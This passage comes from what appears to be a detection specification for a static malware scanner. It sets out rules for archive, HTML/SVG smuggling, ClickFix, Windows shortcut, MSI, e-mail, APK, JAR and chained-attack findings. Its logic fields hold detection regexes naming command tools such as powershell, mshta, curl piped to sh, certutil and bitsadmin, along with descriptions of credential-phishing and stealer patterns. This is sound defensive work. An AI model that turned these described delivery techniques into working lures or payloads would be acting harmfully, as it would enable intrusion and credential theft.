- **Logic:** (a) > 1 EOCD signature (`PK\x05\x06`) in the file, each pointing to a valid CD (concatenated); (b) an LFH scan (`PK\x03\x04`) is compared with the CD entries — LFHs not in the CD or name/size/CRC mismatches; (c) the first LFH offset is > 0 and the preceding data is neither a known magic nor an SFX stub (prepend). Hidden entries (visible only in the LFH) are also extracted as children.
- **Rationale:** Different archivers show different content; parser-differential evasion (CL 9.1).
- **FP:** Low-medium (SFX archives, self-updating JARs).

#### ARC-010 — autorun.inf
`Type:` diskimage, archive · `Sev.:` medium · `Cat.:` delivery · `ATT&CK:` T1091 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.11
- **Logic:** An `autorun.inf` entry in the root directory; if its content is read, the `open=`, `shellexecute=`, `icon=` values are written to the evidence.
- **Rationale:** An auto-run attempt (ineffective on modern Windows, but an indicator of intent).
- **FP:** Low-medium (old installation CD images).

#### ARC-011 — Disk image creation tool and metadata (context)
`Type:` iso, img · `Sev.:` info · `Cat.:` meta · `ATT&CK:` — · `Lib:` pycdlib / stdlib · `Priority:` MVP · `CL:` 4.11
- **Logic:** Primary Volume Descriptor: volume label, system ID, application ID (`IMGBURN`, `MKISOFS`, `OSCDIMG`, `POWERISO`, `PYCDLIB`, `GENISOIMAGE`), creation date. If the ISO9660 and Joliet/UDF file lists differ, "multiple file system mismatch" is added to the evidence (if the same difference involves ≥ 1 executable entry, see ARC-012).
- **Rationale:** Builder clustering (CL 4.11).
- **FP:** Not applicable.

#### ARC-012 — Content difference between file system views in a disk image
`Type:` iso · `Sev.:` high · `Cat.:` structure (`dedup_key: archive_exploit`) · `ATT&CK:` T1027 · `Lib:` pycdlib · `Priority:` NEXT · `CL:` 4.11
- **Logic:** The file lists obtained from the ISO9660, Joliet, Rock Ridge and UDF directories are compared; hit if an executable entry is in one view but not in another.
- **Rationale:** Parser-differential evasion: different tools see different content.
- **FP:** Low.

#### ARC-013 — INF / CPL inside a CAB
`Type:` cab · `Sev.:` medium · `Cat.:` delivery · `ATT&CK:` T1218.002 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.12
- **Logic:** A `.inf` or `.cpl` extension in the CAB (MSCF) CFFILE entries.
- **Rationale:** `control.exe`/`expand` chains.
- **FP:** Medium (driver packages).

#### ARC-014 — Encoded data in the archive comment or entry comments
`Type:` zip · `Sev.:` low · `Cat.:` structure · `ATT&CK:` T1027 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.12
- **Logic:** The EOCD comment field or entry comments are ≥ 256 bytes and contain a base64/hex pattern or a URL. The content is added to the text view (STR checks see it too).
- **Rationale:** Carrying a config or a password.
- **FP:** Medium.

---
### 8.14 HTM — HTML / SVG (smuggling, ClickFix, phishing)

> `Type:` `markup` (`html`, `svg`) and `hta` where appropriate. The file is **never opened in a browser or a JS engine** (CL 4.21). Inline `<script>` blocks are extracted as `html_script` children and also enter the SCR checks. HTM checks look at questions specific to the HTML/SVG context.

#### HTM-001 — HTML smuggling: Blob + download trigger
`Type:` html, svg, html_script · `Sev.:` high → critical: the blob decoded by HTM-002 is `EXEC_TYPES` or an archive/disk image (the decode result of the same artifact) · `Cat.:` delivery (`11.3/delivery/container_executable`, `dedup_key: smuggling`) · `ATT&CK:` T1027.006, T1027.017 (SVG) · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.21, 4.22
- **Logic:** In the same document (a) Blob creation: `new\s+Blob\s*\(`, `new\s+File\s*\(\s*\[`, `Uint8Array`/`ArrayBuffer` + `charCodeAt`; **and** (b) a download trigger: `URL\.createObjectURL\s*\(`, `\.download\s*=`, `msSaveOrOpenBlob`, `msSaveBlob`, `\.click\(\)` (programmatic), `<a[^>]+download=`; **and** (c) large embedded data: a single string ≥ 10 KB (base64/hex/char array) or ≥ 10 KB decoded with `atob(`. All three → hit. Evidence: trigger functions, `download` file name, blob size.
- **Rationale:** Producing a ZIP/ISO/EXE in the browser to evade the network gateway (CL 4.21). If the download file name is executable, the intent is clear.
- **FP:** Medium (web applications that export client-side: CSV/PDF export; in that case the blob's real type is `text`/`pdf`, so it stays at high).

#### HTM-002 — Embedded payload decoding (base64 / XOR / AES hint)
`Type:` html, svg, html_script · `Sev.:` medium → high: the decode result is `EXEC_TYPES` or an archive · `Cat.:` capability (`11.3/capability/layered_obfuscation`, `dedup_key: smuggling`) · `ATT&CK:` T1027.006, T1140 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.21
- **Logic:** String literals ≥ 10 KB (JS strings, `data:` URIs — excluding `data:image/*` —, `<textarea>`/`<div hidden>` content) are decoded as base64/hex; if the result does not start with a recognised magic, single-byte XOR is tried (with a constant appearing in the JS as `^ 0x??` or `^\s*\d+`). AES traces (`CryptoJS\.AES\.decrypt`, `crypto\.subtle\.decrypt`) and a literal key are written to the evidence; **no AES decryption is done** (MVP), only "encrypted smuggling" evidence is produced. A successful decode becomes a child.
- **Rationale:** Revealing the smuggling payload statically (CL 4.21: "the blob is decoded statically and processed as a child").
- **FP:** Medium (font and image embedding).
- **Suppresses:** GEN-017, SCR-010 (same blob).

#### HTM-003 — ClickFix / FakeCAPTCHA / FileFix: writing a command to the clipboard
`Type:` html, svg, html_script, hta · `Sev.:` high → critical: the string written to the clipboard is a command (PowerShell, mshta, cmd, curl|sh, osascript) · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: clickfix`) · `ATT&CK:` T1204.004, T1059.001, T1218.005 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.21, 9.2
- **Logic:** (a) A clipboard write API: `navigator\.clipboard\.writeText\s*\(`, `document\.execCommand\(\s*['"]copy`, `clipboardData\.setData\(`; **and** (b) the written value (a literal or a variable assigned in the same script, ≤ 2000-character window) contains `powershell|pwsh|mshta|cmd(?:\.exe)?\s*/c|curl\s.*\|\s*(?:ba)?sh|osascript|conhost|msiexec|rundll32|certutil|bitsadmin|iex|Invoke-` ; or (c) instructions in the page text (the patterns include Turkish equivalents): `(?:Win(?:dows)?\s*\+\s*R|Windows\s+tuşu\s*\+\s*R|press\s+(?:and\s+hold\s+)?(?:the\s+)?Windows\s+key)`, `Ctrl\s*\+\s*V`, `(?:verify|doğrula)\w*\s+(?:you\s+are|that\s+you\s+are)?\s*(?:human|robot|insan)`, `File Explorer.*address bar|Dosya Gezgini.*adres çubuğu`. Hit: (a) + ((b) or (c)). The copied command is extracted as a `cmdline` child (SCR checks also apply to it).
- **Rationale:** The fastest-growing initial access technique of 2025-2026; there is no legitimate explanation for writing a command to the clipboard and having the user paste it with Win+R (CL 4.21, 9.2).
- **FP:** Low ((a) on its own is common in "copy" buttons; that is why (b) or (c) is required).

#### HTM-004 — Credential form submitted to an external target
`Type:` html, svg · `Sev.:` medium → high: the form target is the Telegram bot API, or the file containing the form is local (an e-mail attachment) and contains a brand logo/title · `Cat.:` capability (`11.3/capability/credential_theft`, `dedup_key: phishing_kit`) · `ATT&CK:` T1566.002, T1056.003 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.21
- **Logic:** `<input[^>]+type\s*=\s*["']?password` **and** (`<form[^>]+action\s*=\s*["']?https?://` or a POST via JS `fetch\(|XMLHttpRequest|\$\.(?:ajax|post)\(`, or `api\.telegram\.org/bot`). Since it is a local HTML attachment, the "brand" heuristic: `Microsoft|Office 365|Outlook|OneDrive|SharePoint|DocuSign|Adobe|Dropbox|WeTransfer|PayPal|DHL|bank` in the `<title>` or text + a logo `<img src=` from an external CDN (CL 4.21 hotlinking).
- **Rationale:** A form in a local HTML file that sends a password to an external server is a credential phishing kit.
- **FP:** Low-medium (saved real login pages).
- **Suppresses:** STR-005 (same Telegram token).

#### HTM-005 — Target e-mail address embedded in a URL/fragment
`Type:` html, svg, html_script · `Sev.:` medium · `Cat.:` delivery (`dedup_key: phishing_kit`) · `ATT&CK:` T1566.002 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.21, 7.2
- **Logic:** A plain or base64-encoded e-mail address after `#`, `?email=`, `?e=`, `&u=` in a URL (`[A-Za-z0-9+/=]{12,}` decode → `[^@\s]+@[^@\s]+\.[a-z]{2,}`); or an e-mail address in a JS variable + `window\.location` / form auto-fill (`\.value\s*=\s*['"][^'"]+@`). The evidence is **masked** (personal data, PRD NFR-04): `<email:hmac8@domain-defanged>`.
- **Rationale:** Personalised phishing (the target's e-mail is pre-filled).
- **FP:** Low.

#### HTM-006 — Automatic redirect
`Type:` html, svg, html_script · `Sev.:` low → medium: the redirect target is in the STR-003/STR-004 category or an IP URL · `Cat.:` delivery · `ATT&CK:` T1204.001 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.21
- **Logic:** `<meta[^>]+http-equiv\s*=\s*["']?refresh[^>]+url\s*=`, `(?:window|document|top|self)\.location(?:\.href)?\s*=`, `location\.(?:replace|assign)\s*\(`, `<iframe[^>]+src\s*=\s*["']?https?://` (invisible: `width=0|height=0|display:\s*none|visibility:\s*hidden`).
- **Rationale:** A local HTML attachment moving the user to a remote page.
- **FP:** High (low), medium (medium).

#### HTM-007 — JS obfuscation and anti-analysis (page)
`Type:` html, svg, html_script · `Sev.:` low → medium: ≥ 2 classes · `Cat.:` capability (`11.3/capability/layered_obfuscation`, `dedup_key: obfuscation`) · `ATT&CK:` T1027, T1622 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.21
- **Logic:** Classes: (a) `eval\(\s*atob\(`, `document\.write\(\s*(?:unescape|atob|decodeURIComponent)\(`; (b) the Dean Edwards packer `eval\(function\(p,a,c,k,e,[dr]\)`; (c) anti-debug `debugger;` ≥ 3 or `debugger` inside `setInterval`, devtools detection (`outerWidth\s*-\s*innerWidth\s*>\s*\d+`), blocking right-click/F12 (`keyCode\s*==\s*123`, `contextmenu.*preventDefault`); (d) SCR-011 obfuscator signatures.
- **Rationale:** Analysis and scanning evasion techniques of phishing kits.
- **FP:** Medium (right-click blocking also exists on legitimate sites).
- **Suppresses:** SCR-011 (same signature, HTML context).

#### HTM-008 — Active content inside an SVG
`Type:` svg · `Sev.:` medium → high: the SVG is an e-mail attachment / standalone file and the script contains a redirect, `atob` or a Blob · `Cat.:` delivery (`dedup_key: smuggling`) · `ATT&CK:` T1027.017, T1059.007 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.22
- **Logic:** `<script`, `on(?:load|error|click|mouseover|begin|end)\s*=`, `<foreignObject`, `(?:xlink:)?href\s*=\s*["']?(?:javascript:|data:text/html)`, `<use[^>]+href\s*=\s*["']?https?://`, `<a[^>]+href` + `window\.location`. Evidence: the element found and the first 200 characters.
- **Rationale:** E-mail filters count SVG as an "image"; an SVG with script is not legitimate as an image (CL 4.22, T1027.017).
- **FP:** Low-medium (interactive SVG graphics; these rarely arrive as e-mail attachments).

#### HTM-009 — Download link to an executable / script file on the page
`Type:` html, svg · `Sev.:` medium · `Cat.:` delivery · `ATT&CK:` T1204.002, T1105 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.21
- **Logic:** Only navigation/download targets count: `<a|area href>`, `<form action>`, `<iframe|embed|object src|data>`. `<script src>`, `<link href>` and `<img src>` are page resources, not downloads; they are excluded (ANALYST_REVIEW ANL-08). The target path ends with `\.(?:exe|scr|msi|js|jse|vbs|vbe|hta|lnk|iso|img|vhdx?|zip|rar|7z|bat|cmd|ps1|one|msix|appx)(?:\?|#|$)` and the host is external. `.js` counts only with the `download` attribute.
- **Rationale:** Downloading a payload directly from an HTML lure.
- **FP:** Medium (software download pages).

#### HTM-010 — Hiding behind a legitimate service / CAPTCHA gate
`Type:` html, html_script · `Sev.:` low · `Cat.:` delivery · `ATT&CK:` T1102, T1608.005 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.21
- **Logic:** `challenges\.cloudflare\.com/turnstile`, `hcaptcha\.com/1/api\.js`, `www\.google\.com/recaptcha` + a local file context (an e-mail attachment HTML) + a redirect (HTM-006 evidence on the same artifact).
- **Rationale:** Phishing kits use a CAPTCHA gate to block crawlers.
- **FP:** High (CAPTCHA is common on legitimate sites).

---

### 8.15 WIN — Windows shortcut derivatives (.url / .library-ms / .searchConnector-ms / .scf / .msc)

> `Type:` `winshortcut` (`url`, `library_ms`, `searchconnector_ms`, `scf`, `msc`). INI formats are parsed with stdlib `configparser` (strict=False, interpolation off), XML formats with `defusedxml`. These types are a small but high-yield pack in the MVP (CVE-2025-24054, GrimResource).

#### WIN-001 — A .url file points to a remote or local executable target
`Type:` url · `Sev.:` medium → high: `URL=file://` + UNC/WebDAV or a target extension in `EXEC_EXT` · `Cat.:` delivery (`dedup_key: remote_content`) · `ATT&CK:` T1204.002, T1105, T1187 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.17
- **Logic:** `URL=` in the `[InternetShortcut]` section: the scheme is `file:`, `\\`, `search-ms:`, `ms-*` or the extension is executable; `WorkingDirectory=` is UNC; `ShowCommand=7`. `http(s)` URLs on their own are not low but **passed** (a normal bookmark); they are reported by STR-001.
- **Rationale:** Pulling a payload over WebDAV and NTLM leakage (CL 4.17).
- **FP:** Low.
- **Suppresses:** STR-010, STR-009.

#### WIN-002 — IconFile / IconLocation UNC (NTLM leak)
`Type:` url, scf, not lnk (LNK-004) · `Sev.:` high · `Cat.:` capability (`dedup_key: ntlm_leak`) · `ATT&CK:` T1187 · `Lib:` stdlib · `Priority:` MVP · `CL:` 4.17
- **Logic:** `IconFile=\\\\` in a `.url`, `IconFile=\\\\…` or `IconFile=` + `http` in the `[Shell]` section of a `.scf`. The host must be external (the STR-010 rule).
- **Rationale:** Triggers authentication even when the folder is merely viewed; there is no legitimate use.
- **FP:** Very low.
- **Suppresses:** STR-010.

#### WIN-003 — .library-ms / .searchConnector-ms remote location
`Type:` library_ms, searchconnector_ms · `Sev.:` high · `Cat.:` capability (`dedup_key: ntlm_leak`) · `ATT&CK:` T1187, T1105 · `Lib:` defusedxml · `Priority:` MVP · `CL:` 4.17, 9.2
- **Logic:** Locations under `<url>`, `<simpleLocation><url>`, `<searchConnectorDescription>` in the XML: `\\\\host`, `\\\\host@SSL`, `DavWWWRoot`, `https?://`. The host must be external.
- **Rationale:** CVE-2025-24054 and WebDAV delivery chains.
- **FP:** Low.
- **Suppresses:** STR-010.

#### WIN-004 — MSC: embedded script or GrimResource
`Type:` msc · `Sev.:` high → critical: a `res://apds.dll/redirect.html` reference · `Cat.:` capability (`11.3/capability/autoexec_doc`, `dedup_key: autoexec`) · `ATT&CK:` T1218.014, T1203 · `Lib:` defusedxml · `Priority:` MVP · `CL:` 4.16
- **Logic:** `<MMC_ConsoleFile>` root; `<script`, `javascript:`, `vbscript:`, `ActiveXObject`, `MMC20\.Application`, `ExecuteShellCommand`, `Document\.ActiveView` in the `StringTable`; `res://apds\.dll/redirect\.html` (GrimResource). The embedded script is extracted as an `html_script` child.
- **Rationale:** Code execution via MMC; GrimResource exists only for exploitation (CL 4.16).
- **FP:** Low (legitimate MSC files contain no script).

---

### 8.16 MSI

> `Type:` `msi`. **Next phase** (PRD 2.2). Tables are read with `olefile`: MSI stream names are stored in a special base64-like encoding; the string table is decoded with `!_StringPool` + `!_StringData` and the schema with `!_Tables`/`!_Columns` (a pure Python implementation of the msitools logic; the external `msiinfo` is not called, PRD S-03).

#### MSI-001 — Dangerous CustomAction type
`Type:` msi · `Sev.:` medium → high: the base type is script (5, 6, 37, 38) or EXE (2, 18, 34, 50) **and** `Type & 0x800` (NoImpersonate → SYSTEM) · `Cat.:` capability (`dedup_key: msi_ca`) · `ATT&CK:` T1218.007, T1059.005, T1059.007 · `Lib:` olefile · `Priority:` NEXT · `CL:` 4.14
- **Logic:** The `Type` value of every row in the `CustomAction` table is decoded as a bitmask: `base = Type & 0x3F`; flags `0x40` continue, `0x80` async, `0x400` deferred, `0x800` NoImpersonate. Named according to the CL 4.14 table (e.g. 3078 = 6 VBScript/Binary + 0x400 + 0x800). Hit: base ∈ {1, 2, 5, 6, 18, 34, 37, 38, 50}. Evidence: action name, Type raw + decoded, Source, the first 200 characters of the Target.
- **Rationale:** The MSI's code execution point during installation; a SYSTEM context is high risk.
- **FP:** Medium (legitimate installers commonly use DLL CustomActions; hence the medium base).

#### MSI-002 — Inline script or command-line CustomAction
`Type:` msi · `Sev.:` high · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: msi_ca`) · `ATT&CK:` T1218.007, T1059 · `Lib:` olefile · `Priority:` NEXT · `CL:` 4.14
- **Logic:** base 37/38 (inline JScript/VBScript) → the `Target` text becomes a `js`/`vbs` child; base 34/50 with `powershell|cmd|mshta|rundll32|certutil|curl|bitsadmin` in the Target → a `cmdline` child. Children enter the SCR checks.
- **Rationale:** Inline script CustomActions are rare in legitimate installers; a command-line CustomAction is a LOLBin chain.
- **FP:** Low-medium.

#### MSI-003 — Executable / script in the Binary table
`Type:` msi · `Sev.:` medium · `Cat.:` delivery (`11.3/delivery/container_executable`, `dedup_key: embedded_exec`) · `ATT&CK:` T1027.009 · `Lib:` olefile · `Priority:` NEXT · `CL:` 4.14
- **Logic:** `Binary` table streams are extracted; those whose real type is `EXEC_TYPES` or a script are evidence. Embedded CABs (the `#cab` streams of the `Media` table) are unpacked as children.
- **Rationale:** Carrying a payload.
- **FP:** Medium (legitimate CustomAction DLLs).

#### MSI-004 — RMM / remote access tool package
`Type:` msi · `Sev.:` low → medium: a relay/instance URL or access key in the `Property` table · `Cat.:` capability · `ATT&CK:` T1219 · `Lib:` olefile · `Priority:` NEXT · `CL:` 4.13, 4.14
- **Logic:** ScreenConnect, AnyDesk, Atera, SimpleHelp, NetSupport, MeshAgent traces (the STR-022 list) and configuration values (`h=`, `k=`, `ACCOUNTID`, `relay`) in the `Property`/`File` tables.
- **Rationale:** RMM packages with an actor configuration are Malicious (CL 11.2); since ownership cannot be determined statically, medium severity + AI context.
- **FP:** High (internal RMM deployment).
- **Suppresses:** STR-022.

---

### 8.17 EML — E-mail (EML / MIME)

> `Type:` `eml`. **Next phase** (PRD 2.2). Parsed with the stdlib `email` package (`policy=email.policy.default`). Attachments and the HTML body become children. SPF/DKIM/DMARC are **not verified** (DNS lookups are forbidden); only existing `Authentication-Results` headers are read.

#### EML-001 — Inconsistent sender headers
`Type:` eml · `Sev.:` low → medium: the `From` domain differs from the `Reply-To` domain **and** the `Return-Path` domain differs from both · `Cat.:` delivery (`11.3/delivery/email_auth_fail`) · `ATT&CK:` T1566, T1585.002 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.23
- **Logic:** The registered domain (eTLD+1; a local public suffix list) is extracted from the `From`, `Reply-To`, `Return-Path`, `Sender` headers and compared. Another e-mail address in the `From` display name (`"ceo@corp.com" <x@evil.tld>`) → medium.
- **Rationale:** Spoofing and redirecting replies to another address.
- **FP:** Medium (marketing platforms, mailing lists).

#### EML-002 — Authentication failed (according to existing headers)
`Type:` eml · `Sev.:` medium · `Cat.:` delivery (`11.3/delivery/email_auth_fail`) · `ATT&CK:` T1566 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.23
- **Logic:** `spf=(?:fail|softfail)`, `dkim=fail`, `dmarc=fail` in the `Authentication-Results` headers. Only the topmost (most recently added) header from the receiving side is considered; headers lower in the chain (which the sender could add) are ignored.
- **Rationale:** The CL 11.3 "SPF/DKIM/DMARC failed" signal.
- **FP:** Medium (forwarded e-mails, mailing lists).

#### EML-003 — Risky attachment
`Type:` eml · `Sev.:` medium → high: the attachment's real type is `EXEC_TYPES` or `diskimage`, or the declared `Content-Type` contradicts the real type · `Cat.:` delivery (`11.3/delivery/container_executable`, `dedup_key: container_exec`) · `ATT&CK:` T1566.001 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.23
- **Logic:** For every MIME part (including inline ones): file name (`Content-Disposition` `filename`, RFC 2231 decoded), the declared `Content-Type`, the real type. Attachments become children and go through their own checks; this check only reports the delivery risk **at the e-mail level**. Attachment names are also added to the evidence according to the GEN-002..005 rules.
- **Rationale:** An executable attachment or container in e-mail delivery (CL 11.3).
- **FP:** Medium (internal software distribution).

#### EML-004 — Displayed link text in the HTML body does not match the real target
`Type:` eml, html · `Sev.:` medium · `Cat.:` delivery · `ATT&CK:` T1566.002 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.23
- **Logic:** `<a href="X">Y</a>`: Y looks like a URL or domain (`https?://` or `[\w-]+\.[a-z]{2,}`) and Y's registered domain differs from X's.
- **Rationale:** Classic phishing deception.
- **FP:** Medium (tracking/redirect services: `safelinks.protection.outlook.com` and ESP click trackers are allowlisted).

#### EML-005 — Nested e-mail / TNEF / e-mail inside an attachment
`Type:` eml · `Sev.:` low · `Cat.:` delivery · `ATT&CK:` T1566.001 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.23
- **Logic:** A `message/rfc822` part, a `.eml`/`.msg` attachment, `winmail.dat` (`application/ms-tnef`). Processed as a child (TNEF unpacking NEXT+).
- **Rationale:** A nested structure to evade filters.
- **FP:** Medium (forwarded e-mails).

---

### 8.18 APK — Android (basic)

> `Type:` `apk`. **Next phase.** The binary XML manifest is read with `androguard` (optional) or with a small AXML parser (stdlib). The checks use ATT&CK Mobile IDs (CL 4.19).

#### APK-001 — High-risk permission combination
`Type:` apk · `Sev.:` medium → high: `BIND_ACCESSIBILITY_SERVICE` + (`SYSTEM_ALERT_WINDOW` or `READ_SMS`/`RECEIVE_SMS`) · `Cat.:` capability (`11.3/capability/credential_theft`) · `ATT&CK:` T1453, T1417, T1636 · `Lib:` androguard / stdlib · `Priority:` NEXT · `CL:` 4.19
- **Logic:** Permission list: `SEND_SMS`, `READ_SMS`, `RECEIVE_SMS`, `BIND_ACCESSIBILITY_SERVICE`, `BIND_DEVICE_ADMIN`, `REQUEST_INSTALL_PACKAGES`, `SYSTEM_ALERT_WINDOW`, `QUERY_ALL_PACKAGES`, `BIND_NOTIFICATION_LISTENER_SERVICE`, `READ_CONTACTS`, `RECORD_AUDIO`, `READ_CALL_LOG`. ≥ 3 sensitive permissions → medium.
- **Rationale:** A banker/spyware capability profile (CL 4.19).
- **FP:** Medium (accessibility apps, SMS apps).

#### APK-002 — Dynamic code loading / encrypted DEX
`Type:` apk · `Sev.:` medium → high: a high-entropy (≥ 7.5) file of ≥ 64 KB under `assets/` or `res/raw/` + `DexClassLoader` · `Cat.:` capability (`11.3/capability/injection_shellcode`) · `ATT&CK:` T1407 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.19
- **Logic:** `Ldalvik/system/DexClassLoader;`, `InMemoryDexClassLoader`, `PathClassLoader` + `loadClass` in DEX string tables; `assets/*.dex`/`*.jar`/high-entropy blobs in ZIP entries; known packer traces (`libjiagu.so`, `libsecexe.so`, `libDexHelper.so`, `libprotectClass.so`).
- **Rationale:** The real payload being in a second stage (dropper).
- **FP:** Medium (legitimate packers, game engines).

#### APK-003 — Signed with a debug / test certificate
`Type:` apk · `Sev.:` low · `Cat.:` signature · `ATT&CK:` T1655 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 3.7, 4.19
- **Logic:** The certificate subject in `META-INF/*.RSA|*.DSA|*.EC` is `CN=Android Debug` or the AOSP test key (`C=US, ST=California, L=Mountain View, O=Android, OU=Android, CN=Android`); no v2/v3 signature block (`APK Sig Block 42`).
- **Rationale:** An indicator of repackaging or sideload distribution.
- **FP:** Medium (internal test builds).

---

### 8.19 JAR — Java (basic)

> `Type:` `jar`. **Next phase.** `MANIFEST.MF` and `.class` constant pools are read with the stdlib (no decompilation).

#### JAR-001 — Command execution and dynamic class loading
`Type:` jar · `Sev.:` medium → high: `Runtime.exec`/`ProcessBuilder` together with `URLClassLoader`/`defineClass` · `Cat.:` capability · `ATT&CK:` T1059, T1620 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.18
- **Logic:** `java/lang/Runtime.exec`, `java/lang/ProcessBuilder`, `java/net/URLClassLoader`, `java/lang/ClassLoader.defineClass`, `javax/script/ScriptEngineManager`, `java/lang/reflect/Method.invoke` in constant pool `CONSTANT_Methodref`/`Class` entries.
- **Rationale:** The capability set of families such as STRRAT and Adwind.
- **FP:** Medium (build tools, IDE plugins).

#### JAR-002 — Java agent or suspicious manifest
`Type:` jar · `Sev.:` medium · `Cat.:` capability · `ATT&CK:` T1059 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.18
- **Logic:** `Premain-Class`, `Agent-Class`, `Launcher-Agent-Class`, `Can-Redefine-Classes: true` in `MANIFEST.MF`; an obfuscated `Main-Class` name (a chain of single-letter packages/classes `^[a-zA-Z](?:\.[a-zA-Z]){2,}$`).
- **Rationale:** A Java agent can modify the bytecode of other processes.
- **FP:** Medium (APM and profiler tools).

#### JAR-003 — Embedded native or encrypted resource
`Type:` jar · `Sev.:` medium · `Cat.:` structure (`dedup_key: embedded_exec`) · `ATT&CK:` T1027.009 · `Lib:` stdlib · `Priority:` NEXT · `CL:` 4.18
- **Logic:** Non-`.class` entries whose real type is PE/ELF/Mach-O/JAR or which are ≥ 32 KB with entropy ≥ 7.5.
- **Rationale:** A second stage or an encrypted config.
- **FP:** Medium (legitimate JARs with JNI libraries).

---

### 8.20 CMB — Correlation (combination) checks

> CMB checks use the **unsuppressed findings** of other checks as input and run **at the end** of the pipeline's check stage (after all artifacts are done, before merging). `Type:` the root artifact (`root`) or the specified type. CMBs with a "**chain**" scope run on the root artifact and look at the findings of the whole subtree. The evidence kind is `finding_ref`; a CMB finding does not delete the findings it relies on, but thanks to `dedup_key` the same capability is not counted twice in scoring (Section 9.3).
>
> Why CMBs exist: cases where a single check cannot say critical with its own evidence, but **several independent strong signals combining in the same place** prove malicious intent (CL 11.1 "Malicious: at least one of... (b) evidence of an explicit malicious capability").

#### CMB-001 — Macro document: auto-exec + command/download
`Type:` office (artifact and VBA children) · `Sev.:` critical · `Cat.:` capability (`11.3/capability/autoexec_doc`, `dedup_key: autoexec`) · `ATT&CK:` T1204.002, T1059.005, T1105 · `Lib:` — · `Priority:` MVP · `CL:` 4.6, 11.1
- **Logic:** The document's VBA children have OFF-002 (auto-exec) **and** (OFF-003 command execution **or** OFF-005 critical) **and** (OFF-004 download or a URL in STR-001) findings.
- **Rationale:** "AutoOpen + Shell + URL" is the full pattern of PRD UC-04: the capability to pull content from the network and run it when the user opens the document.
- **FP:** Low (corporate automation macros rarely carry all three together; if they do, it is already a high-risk practice).

#### CMB-002 — Macro + "enable content" lure
`Type:` office · `Sev.:` high · `Cat.:` delivery · `ATT&CK:` T1204.002, T1566.001 · `Lib:` — · `Priority:` MVP · `CL:` 4.6
- **Logic:** OFF-001 (or OFF-008) **and** the OFF-020 lure evidence.
- **Rationale:** Social engineering steering the user to enable the macro + the presence of a macro.
- **FP:** Low.

#### CMB-003 — LNK → LOLBin chain inside a container
`Type:` root (chain) · `Sev.:` critical · `Cat.:` delivery (`11.3/delivery/container_executable`, `dedup_key: container_exec`) · `ATT&CK:` T1204.002, T1553.005, T1218 · `Lib:` — · `Priority:` MVP · `CL:` 4.11, 9.2
- **Logic:** An LNK with an LNK-001 (LOLBin target) finding under an `archive`/`diskimage` node in the artifact tree **and** one of the following: ARC-006 (hidden file) in the same container, LNK-002 (padding), LNK-005 (appended data), or an SCR-004/SCR-005 finding in the LNK's `cmdline` child.
- **Rationale:** The Qakbot/IcedID/BumbleBee-type ISO/ZIP → LNK → LOLBin chain; this structure is not used in legitimate software distribution (PRD UC-02).
- **FP:** Low.

#### CMB-004 — Executable disguised as a document
`Type:` root and every artifact · `Sev.:` critical · `Cat.:` delivery (`11.3/delivery/ext_mismatch`, `dedup_key: masquerade`) · `ATT&CK:` T1036.007, T1036.008 · `Lib:` — · `Priority:` MVP · `CL:` 3.2, 11.3
- **Logic:** On the same artifact (a) GEN-001 high **or** GEN-002 high **or** GEN-003 **or** LNK-007; **and** (b) at least one of: PE-025 (document icon), PE-028 (unsigned), PE-001 (packer), GEN-013 (padding), SCR-005/SCR-004.
- **Rationale:** Extension deception with executable content combined with a second independent signal such as being unsigned/packed (PRD UC-01: `invoice.pdf.exe`).
- **FP:** Low.

#### CMB-005 — Encoded payload decoded with executable output
`Type:` root (chain) · `Sev.:` critical · `Cat.:` capability (`11.3/capability/layered_obfuscation`, `dedup_key: embedded_pe`, `override: decoded_download_execute` only if CMB-006 is also present) · `ATT&CK:` T1027, T1140 · `Lib:` — · `Priority:` MVP · `CL:` 2.2, 4.5, 4.21
- **Logic:** A GEN-017, SCR-010 or HTM-002 finding escalated to high (decode result in `EXEC_TYPES`) **and** at least one high/critical finding in the decoded child (e.g. PE-010, SCR-005).
- **Rationale:** An executable carrying a strong indicator on its own emerging from inside a hidden layer is evidence of deliberate multi-layer delivery.
- **FP:** Low.

#### CMB-006 — Full delivery chain: download + execute + persistence/defense evasion
`Type:` root (chain) · `Sev.:` critical · `Cat.:` capability (`11.3/capability/download_cradle`, `dedup_key: download_exec`) · `ATT&CK:` T1105, T1059, T1547.001, T1562.001 · `Lib:` — · `Priority:` MVP · `CL:` 11.1
- **Logic:** In the tree (on any artifact) download (SCR-004/OFF-004/PE-016 medium) **and** execution (SCR-006/OFF-003/LNK-001) **and** (persistence SCR-012/STR-015/PE-015 medium **or** defense evasion SCR-008/SCR-013/STR-016/PE-017).
- **Rationale:** Three independent capabilities combining in the same delivery chain.
- **FP:** Low-medium (installation packages may download + execute + use a Run key; that is why the first two conditions must be on **the same artifact or in a parent-child** relationship).

#### CMB-007 — Stealer profile
`Type:` root (chain) · `Sev.:` critical · `Cat.:` capability (`11.3/capability/credential_theft`, `dedup_key: credential_theft`) · `ATT&CK:` T1555, T1567 · `Lib:` — · `Priority:` MVP · `CL:` 6.9 CP-5
- **Logic:** Credential targeting (STR-019 high, PE-013, SCR-015 or NET-005) **and** an exfil channel (STR-005, NET-006, HTM-004) on the same artifact or in the same subtree.
- **Rationale:** Data collection + an outbound channel together is the definition of a stealer.
